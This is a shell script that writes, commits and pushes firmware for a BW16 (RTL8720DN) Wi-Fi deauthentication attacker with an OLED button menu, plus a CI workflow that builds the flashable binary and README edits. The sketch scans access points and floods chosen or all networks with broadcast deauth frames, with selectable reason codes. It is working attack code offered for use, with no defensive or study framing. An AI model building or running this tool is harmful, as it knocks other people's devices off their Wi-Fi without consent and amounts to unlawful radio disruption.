set -euo pipefail

git clone https://github.com/Aethers2026/BW16-Valz.git
cd BW16-Valz
git checkout main
git pull --ff-only
git checkout -b feat/ssd1306-remap

# 1. sketch folder harus sama dengan nama .ino
git mv BW16_Scanner BW16_Deauther
git rm .github/workflows/build-bw16-scanner.yml

# 2. sketch final: SSD1306 SW-I2C di 25/26, UP=PA13, SEL=PA30, DOWN=PA14
cat > BW16_Deauther/BW16_Deauther.ino <<'INO'
/*
 *  BW16 (RTL8720DN) Deauther - 3 TOMBOL + BOOT = BACK
 *  OLED 128x64 SSD1306, I2C SOFTWARE, semua tombol aktif LOW (pull-up internal)
 *
 *  SDA = PA25 (D7)   SCL = PA26 (D8)
 *  UP  = PA13 (D11)  DOWN = PA14 (D10)  SEL = PA30 (D3)
 *  PA7 = BOOT (back) -- set USE_BOOT_BACK 0 kalau board-mu beda
 *
 *  UP/DOWN  = navigasi
 *  SEL      = pilih / tandai ; TAHAN di daftar target = mulai
 *  BOOT     = kembali
 *
 *  CATATAN PIN:
 *  - OLED di PA25/PA26 memakai software I2C (U8g2 SW_I2C), bukan Wire.
 *    Kalau OLED blank: tukar OLED_SDA dan OLED_SCL di bawah (jadi 26/25).
 *  - PA13 juga terhubung ke LED_B onboard; LED bisa ikut menyala redup
 *    saat tombol UP ditekan. Tidak mengganggu fungsi tombol.
 */

#include <Arduino.h>
#include <SPI.h>
#ifndef SPI_MODE0
#define SPI_MODE0 0x00
#define SPI_MODE1 0x01
#define SPI_MODE2 0x02
#define SPI_MODE3 0x03
#endif
#include <Wire.h>
#include <U8g2lib.h>
#include <vector>
#include "wifi_conf.h"
#include "wifi_drv.h"
#include "wifi_cust_tx.h"
#include "WiFi.h"

#define BTN_UP   PA13
#define BTN_DOWN PA14
#define BTN_SEL  PA30
#define BTN_BACK PA7

#define OLED_SDA 25   // PA25 / D7
#define OLED_SCL 26   // PA26 / D8

#define USE_BOOT_BACK 1   // 0 = pakai Serial debug, tanpa tombol back

#define BTN_SEL_LONG 0x100
#define BTN_BACK_EV  0x101

#define BURST      10
#define MAX_LIST   64
#define ROWS       4
#define DEBOUNCE   2
#define HOLD_MS    600
#define REP_DELAY  420
#define REP_RATE   140

// urutan argumen U8g2 SW-I2C: rotation, clock, data, reset
U8G2_SSD1306_128X64_NONAME_F_SW_I2C u8g2(U8G2_R0, OLED_SCL, OLED_SDA, U8X8_PIN_NONE);

struct Target {
  String  ssid;
  uint8_t bssid[6];
  int16_t rssi;
  uint8_t ch;
};

enum Screen { SCR_SPLASH, SCR_MENU, SCR_SCAN, SCR_LIST, SCR_ATTACK, SCR_INFO, SCR_NOAP };
enum Band   { BAND_ALL, BAND_24, BAND_5 };

Screen scr  = SCR_SPLASH;
Band   band = BAND_ALL;

std::vector<Target>  targets;
std::vector<uint8_t> view;
std::vector<uint8_t> attackList;
std::vector<bool>    marked;

int      cursor = 0, top = 0;
uint8_t  curIdx = 0;
uint8_t  rsnPos = 1;
bool     running = false;
uint32_t packets = 0;
volatile bool scanDone = false;

const uint8_t REASONS[] = { 1, 2, 3, 7, 8 };
const uint8_t RSN_CNT   = sizeof(REASONS);

const char* BCAST = "\xFF\xFF\xFF\xFF\xFF\xFF";

/* ---------------- Tombol ---------------- */
struct Btn {
  uint8_t  pin;
  bool     raw;
  bool     stable;
  uint8_t  cnt;
  uint32_t downAt;
  uint32_t nextRep;
  bool     longSent;
  bool     tap;
  bool     longEv;

  Btn(uint8_t p)
    : pin(p), raw(true), stable(true), cnt(0),
      downAt(0), nextRep(0), longSent(false), tap(false), longEv(false) {}
};

Btn btns[4] = { Btn(BTN_UP), Btn(BTN_DOWN), Btn(BTN_SEL), Btn(BTN_BACK) };
enum { K_UP, K_DOWN, K_SEL, K_BACK };
const uint8_t NB = 4;

/* SEL: pendek = saat dilepas. UP/DOWN: saat ditekan + repeat. */
void pollButtons() {
  uint32_t now = millis();
  for (uint8_t i = 0; i < NB; i++) {
    Btn &b = btns[i];
    bool s = digitalRead(b.pin);

    if (s != b.raw) { b.raw = s; b.cnt = 0; }
    else if (b.cnt < 8) b.cnt++;

    if (b.cnt >= DEBOUNCE && s != b.stable) {
      b.stable = s;
      if (!s) {
        b.downAt   = now;
        b.longSent = false;
        b.nextRep  = now + REP_DELAY;
      } else if (!b.longSent) {
        b.tap = true;
      }
    }

    if (i == K_SEL && !b.stable && !b.longSent && now - b.downAt >= HOLD_MS) {
      b.longSent = true;
      b.longEv   = true;
    }
  }
}

int readButtons() {
  pollButtons();
  uint32_t now = millis();

  if (btns[K_SEL].longEv) { btns[K_SEL].longEv = false; return BTN_SEL_LONG; }
  if (btns[K_SEL].tap)    { btns[K_SEL].tap = false;    return BTN_SEL; }
  if (btns[K_BACK].tap)   { btns[K_BACK].tap = false;   return BTN_BACK_EV; }

  for (uint8_t i = 0; i < 2; i++) {
    Btn &b = btns[i];
    if (b.tap) {
      b.tap = false;
      b.nextRep = now + REP_DELAY;
      return i == K_UP ? BTN_UP : BTN_DOWN;
    }
    if (!b.stable && now >= b.nextRep) {
      b.nextRep = now + REP_RATE;
      return i == K_UP ? BTN_UP : BTN_DOWN;
    }
  }
  return 0;
}

/* ---------------- Helper ---------------- */
const char* bandTag() { return band == BAND_ALL ? "ALL" : band == BAND_24 ? "2.4G" : "5G"; }

bool inBand(uint8_t ch) {
  if (band == BAND_ALL) return true;
  if (band == BAND_24)  return ch <= 14;
  return ch > 14;
}

void buildView() {
  view.clear();
  for (size_t i = 0; i < targets.size(); i++)
    if (inBand(targets[i].ch)) view.push_back(i);
  cursor = 0; top = 0;
}

String fit(const String &s, int maxw) {
  String o = s;
  while (o.length() > 1 && u8g2.getStrWidth(o.c_str()) > maxw)
    o.remove(o.length() - 1);
  return o;
}

/* ---------------- Scan ---------------- */
rtw_result_t scanHandler(rtw_scan_handler_result_t *r) {
  if (r->scan_complete) { scanDone = true; return RTW_SUCCESS; }
  if (targets.size() >= MAX_LIST) return RTW_SUCCESS;

  rtw_scan_result_t *rec = &r->ap_details;
  rec->SSID.val[rec->SSID.len] = 0;

  Target t;
  t.ssid = String((const char *)rec->SSID.val);
  if (!t.ssid.length()) t.ssid = "<hidden>";
  t.rssi = rec->signal_strength;
  t.ch   = rec->channel;
  memcpy(t.bssid, rec->BSSID.octet, 6);

  for (auto &o : targets)
    if (!memcmp(o.bssid, t.bssid, 6)) return RTW_SUCCESS;

  targets.push_back(t);
  return RTW_SUCCESS;
}

/* ---------------- Gambar ---------------- */
void drawHeader(const char* title, const char* tag) {
  u8g2.drawBox(0, 0, 128, 12);
  u8g2.setDrawColor(0);
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(2, 9, title);
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(125 - u8g2.getStrWidth(tag), 9, tag);
  u8g2.setDrawColor(1);
}

void drawFooter(const String &s) {
  u8g2.drawHLine(0, 53, 128);
  u8g2.setFont(u8g2_font_4x6_tr);
  u8g2.drawStr(2, 62, s.c_str());
}

void drawBars(int x, int base, int rssi) {
  int lvl = rssi > -55 ? 5 : rssi > -65 ? 4 : rssi > -75 ? 3 : rssi > -85 ? 2 : 1;
  for (int i = 0; i < 5; i++) {
    int h = 2 + i * 2;
    if (i < lvl) u8g2.drawBox(x + i * 3, base - h, 2, h);
    else         u8g2.drawFrame(x + i * 3, base - h, 2, h);
  }
}

void drawSplash() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_helvB14_tr);
  u8g2.drawStr(14, 26, "BW16");
  u8g2.setFont(u8g2_font_7x13B_tr);
  u8g2.drawStr(14, 42, "DEAUTHER");
  u8g2.drawFrame(14, 48, 100, 4);
  u8g2.drawBox(14, 48, (millis() / 8) % 100, 4);
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(14, 62, "SSD1306 - 3KEY + BOOT");
  u8g2.sendBuffer();
}

void drawMenu() {
  u8g2.clearBuffer();
  drawHeader("DEAUTHER", bandTag());

  String items[5] = {
    "Scan Targets", "Deauth All", "Stop Attack",
    String("Band: ") + bandTag(), "Info"
  };

  u8g2.setFont(u8g2_font_6x10_tr);
  for (int i = 0; i < 5; i++) {
    int y = 26 + i * 8;
    if (i == cursor) { u8g2.drawBox(0, y - 6, 128, 8); u8g2.setDrawColor(0); }
    u8g2.drawStr(6, y, items[i].c_str());
    u8g2.setDrawColor(1);
  }
  u8g2.sendBuffer();
}

void drawScan() {
  u8g2.clearBuffer();
  drawHeader("SCANNING", bandTag());
  int cx = 64, cy = 32;
  for (int i = 0; i < 3; i++) {
    int r = ((millis() / 40) % 18) + i * 7;
    if (r < 26) u8g2.drawCircle(cx, cy, r);
  }
  u8g2.drawDisc(cx, cy, 2);
  u8g2.setFont(u8g2_font_6x10_tr);
  String s = String((int)targets.size()) + " AP";
  u8g2.drawStr((128 - u8g2.getStrWidth(s.c_str())) / 2, 60, s.c_str());
  u8g2.sendBuffer();
}

void drawList() {
  u8g2.clearBuffer();
  drawHeader("TARGETS", bandTag());
  int n = view.size();

  for (int i = 0; i < ROWS; i++) {
    int idx = top + i;
    if (idx >= n) break;
    int y = 13 + i * 10;
    bool sel = (idx == cursor);
    if (sel) { u8g2.drawBox(0, y, 128, 10); u8g2.setDrawColor(0); }

    uint8_t ti = view[idx];
    Target &t = targets[ti];

    u8g2.setFont(u8g2_font_5x7_tr);
    u8g2.drawStr(2, y + 8, marked[ti] ? "*" : " ");

    u8g2.drawFrame(8, y + 1, 17, 8);
    u8g2.drawStr(9, y + 8, t.ch > 14 ? "5G" : "2.4");

    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawStr(28, y + 8, fit(t.ssid, 72).c_str());

    drawBars(105, y + 9, t.rssi);
    u8g2.setDrawColor(1);
  }

  int mc = 0; for (bool b : marked) if (b) mc++;
  drawFooter(String(n) + " AP|SEL mark|hold go" + (mc ? " (" + String(mc) + ")" : ""));
  u8g2.sendBuffer();
}

void drawAttack() {
  if (attackList.empty()) { scr = SCR_LIST; return; }
  Target &t = targets[attackList[curIdx]];

  u8g2.clearBuffer();
  drawHeader("DEAUTHING", bandTag());

  int t3 = (millis() / 150) % 3;
  u8g2.drawDisc(20, 33, 1);
  for (int i = 0; i < 3; i++) {
    if (i == t3) continue;
    u8g2.drawCircle(20, 33, 6 + i * 6, U8G2_DRAW_UPPER_RIGHT | U8G2_DRAW_LOWER_RIGHT);
  }

  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(48, 22, fit(t.ssid, 76).c_str());

  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(48, 33, (String("CH ") + String(t.ch)).c_str());
  u8g2.drawStr(48, 43, (String("RSN ") + String(REASONS[rsnPos])).c_str());
  u8g2.drawStr(48, 51, (String(curIdx + 1) + "/" + String(attackList.size())).c_str());

  drawFooter(String(packets) + " pkt|SEL stop|UD rsn");
  u8g2.sendBuffer();
}

void drawInfo() {
  u8g2.clearBuffer();
  drawHeader("INFO", "v5");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(4, 22, "BW16 Deauther 3 key");
  u8g2.drawStr(4, 32, "SEL = mark / pilih");
  u8g2.drawStr(4, 42, "Tahan SEL = mulai");
  u8g2.drawStr(4, 52, "BOOT = kembali");
  drawFooter("SSD1306 SDA25 SCL26");
  u8g2.sendBuffer();
}

void drawNoAP() {
  u8g2.clearBuffer();
  drawHeader("SCAN", bandTag());
  u8g2.setFont(u8g2_font_7x13B_tr);
  u8g2.drawStr(24, 34, "No network");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(20, 46, "coba band lain");
  u8g2.sendBuffer();
}

/* ---------------- Aksi ---------------- */
void startScan() {
  targets.clear(); view.clear(); marked.clear();
  scanDone = false;
  scr = SCR_SCAN;

  if (wifi_scan_networks(scanHandler, NULL) != RTW_SUCCESS) { scr = SCR_MENU; return; }

  uint32_t t0 = millis();
  while (!scanDone && millis() - t0 < 7000) {
    drawScan();
    delay(30);
  }
  delay(150);

  for (size_t i = 1; i < targets.size(); i++) {
    Target k = targets[i];
    int j = (int)i - 1;
    while (j >= 0 && targets[j].rssi < k.rssi) { targets[j + 1] = targets[j]; j--; }
    targets[j + 1] = k;
  }

  marked.assign(targets.size(), false);
  buildView();

  if (view.empty()) {
    scr = SCR_NOAP;
    uint32_t t1 = millis();
    while (millis() - t1 < 1500) { drawNoAP(); delay(30); }
    scr = SCR_MENU;
    cursor = 0;
    return;
  }
  scr = SCR_LIST;
}

void startAttack(std::vector<uint8_t> list) {
  if (list.empty()) return;
  attackList = list;
  curIdx = 0; packets = 0; running = true;
  scr = SCR_ATTACK;
}

void stopAttack() {
  running = false;
  attackList.clear();
  scr = SCR_LIST;
}

/* ---------------- Setup ---------------- */
void setup() {
#if USE_BOOT_BACK
  pinMode(BTN_BACK, INPUT_PULLUP);
#else
  Serial.begin(115200);
#endif

  pinMode(BTN_UP,   INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_SEL,  INPUT_PULLUP);

  u8g2.begin();
  u8g2.setContrast(200);

  WiFi.enableConcurrent();
  WiFi.status();

  uint32_t t0 = millis();
  while (millis() - t0 < 1800) drawSplash();

  scr = SCR_MENU;
}

/* ---------------- Loop ---------------- */
void loop() {
  int b = readButtons();

  switch (scr) {
    case SCR_MENU:
      if (b == BTN_UP   && cursor > 0) cursor--;
      if (b == BTN_DOWN && cursor < 4) cursor++;
      if (b == BTN_SEL) {
        if (cursor == 0) startScan();
        else if (cursor == 1) {
          if (targets.empty()) startScan();
          if (scr == SCR_LIST && !view.empty()) startAttack(view);
        }
        else if (cursor == 2) stopAttack();
        else if (cursor == 3) {
          band = (Band)((band + 1) % 3);
          if (!targets.empty()) { int mc = cursor; buildView(); cursor = mc; }
        }
        else scr = SCR_INFO;
      }
      break;

    case SCR_LIST:
      if (view.empty()) { scr = SCR_MENU; cursor = 0; break; }
      if (b == BTN_UP && cursor > 0) {
        cursor--;
        if (cursor < top) top = cursor;
      }
      if (b == BTN_DOWN && cursor < (int)view.size() - 1) {
        cursor++;
        if (cursor >= top + ROWS) top = cursor - ROWS + 1;
      }
      if (b == BTN_SEL) marked[view[cursor]] = !marked[view[cursor]];
      if (b == BTN_SEL_LONG) {
        std::vector<uint8_t> sel;
        for (size_t i = 0; i < view.size(); i++)
          if (marked[view[i]]) sel.push_back(view[i]);
        startAttack(sel.empty() ? view : sel);
      }
      if (b == BTN_BACK_EV) { scr = SCR_MENU; cursor = 0; }
      break;

    case SCR_ATTACK:
      if (b == BTN_SEL || b == BTN_BACK_EV) stopAttack();
      if (b == BTN_UP)   rsnPos = (rsnPos + 1) % RSN_CNT;
      if (b == BTN_DOWN) rsnPos = (rsnPos + RSN_CNT - 1) % RSN_CNT;
      break;

    case SCR_INFO:
      if (b) { scr = SCR_MENU; cursor = 0; }
      break;

    default: break;
  }

  switch (scr) {
    case SCR_MENU:   drawMenu();   break;
    case SCR_SCAN:   drawScan();   break;
    case SCR_LIST:   drawList();   break;
    case SCR_ATTACK: drawAttack(); break;
    case SCR_INFO:   drawInfo();   break;
    default: break;
  }

  if (running && !attackList.empty()) {
    Target &t = targets[attackList[curIdx]];
    wext_set_channel(WLAN0_NAME, t.ch);
    delay(1);
    for (int i = 0; i < BURST; i++) {
      wifi_tx_deauth_frame(t.bssid, (void *)BCAST, REASONS[rsnPos]);
      delayMicroseconds(700);
    }
    packets += BURST;
    curIdx++;
    if (curIdx >= attackList.size()) curIdx = 0;
  }

  delay(10);
}
INO

# 3. workflow valid: env runner.* hanya di level step
cat > .github/workflows/build-bw16-deauther.yml <<'YML'
name: Build BW16 Deauther BIN

on:
  workflow_dispatch:
  push:
    branches:
      - feat/ssd1306-remap
    paths:
      - 'BW16_Deauther/**'
      - '.github/workflows/build-bw16-deauther.yml'

permissions:
  contents: read

concurrency:
  group: bw16-build-${{ github.ref }}
  cancel-in-progress: true

jobs:
  build:
    runs-on: windows-2022
    timeout-minutes: 30
    env:
      BOARD_INDEX: https://raw.githubusercontent.com/Ameba-AIoT/ameba-arduino-d/master/Arduino_package/package_realtek.com_amebad_index.json

    steps:
      - uses: actions/checkout@v4

      - uses: arduino/setup-arduino-cli@v2
        with:
          version: 1.3.1

      - name: Install Realtek AmebaD core
        env:
          ARDUINO_DIRECTORIES_DATA: ${{ runner.temp }}\arduino-data
        run: |
          arduino-cli core update-index --additional-urls "$env:BOARD_INDEX"
          if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
          arduino-cli core install realtek:AmebaD@3.1.7 --additional-urls "$env:BOARD_INDEX"

      - name: Install U8g2 library
        env:
          ARDUINO_DIRECTORIES_DATA: ${{ runner.temp }}\arduino-data
        run: |
          arduino-cli lib install "U8g2"
          if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }

      - name: Compile BW16 Deauther and collect application image
        env:
          ARDUINO_DIRECTORIES_DATA: ${{ runner.temp }}\arduino-data
        run: |
          $build = Join-Path $env:RUNNER_TEMP 'bw16-build'
          $imageName = 'km0_km4_image2.bin'
          $toolImage = Join-Path $env:ARDUINO_DIRECTORIES_DATA "packages/realtek/tools/ameba_d_tools/1.1.3/$imageName"
          if (Test-Path $toolImage) { Remove-Item -LiteralPath $toolImage }
          arduino-cli compile --fqbn realtek:AmebaD:Ai-Thinker_BW16 --warnings default --build-path "$build" BW16_Deauther
          if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }

          $image = Join-Path $build $imageName
          if (!(Test-Path $image)) { $image = $toolImage }
          if (!(Test-Path $image) -or (Get-Item $image).Length -eq 0) {
            throw "Core Realtek tidak menghasilkan $imageName."
          }
          New-Item -ItemType Directory -Path firmware-output | Out-Null
          Copy-Item -LiteralPath $image -Destination firmware-output

      - name: Upload firmware BIN
        uses: actions/upload-artifact@v4
        with:
          name: BW16-Deauther-SSD1306-BIN
          path: firmware-output/km0_km4_image2.bin
          if-no-files-found: error
YML

# 4. README: pin, tipe OLED, dan path sketch
sed -i 's#PA26 / D8#@@TMP@@#g; s#PA25 / D7#PA26 / D8#g; s#@@TMP@@#PA25 / D7#g' README.md
sed -i 's#PA15 / D9#PA13 / D11#g; s#PA12 / D12#PA30 / D3#g' README.md
sed -i 's#SH1106#SSD1306#g; s#BW16_Scanner#BW16_Deauther#g' README.md
sed -i '/^## Status GitHub Actions/,$d' README.md

cat >> README.md <<'MD'
## Build (GitHub Actions)

Workflow `.github/workflows/build-bw16-deauther.yml` meng-compile sketch ini di runner Windows dan mengunggah `km0_km4_image2.bin` sebagai artifact `BW16-Deauther-SSD1306-BIN`.

- Otomatis jalan pada setiap push ke branch `feat/ssd1306-remap`.
- Manual: tab **Actions** → **Build BW16 Deauther BIN** → **Run workflow** → pilih branch `feat/ssd1306-remap`, atau `gh workflow run build-bw16-deauther.yml --ref feat/ssd1306-remap`.
- Unduh hasil: `gh run download -n BW16-Deauther-SSD1306-BIN`.

Kalau OLED blank setelah flash, tukar `OLED_SDA` dan `OLED_SCL` di sketch (25 ↔ 26), lalu push ulang.
MD

git add -A
git commit -m "Remap OLED to SSD1306 SW-I2C on PA25/PA26, buttons PA13/PA30/PA14, fix CI build"
git push -u origin feat/ssd1306-remap

# 5. picu workflow dan pantau
gh workflow run build-bw16-deauther.yml --ref feat/ssd1306-remap
sleep 5
gh run watch
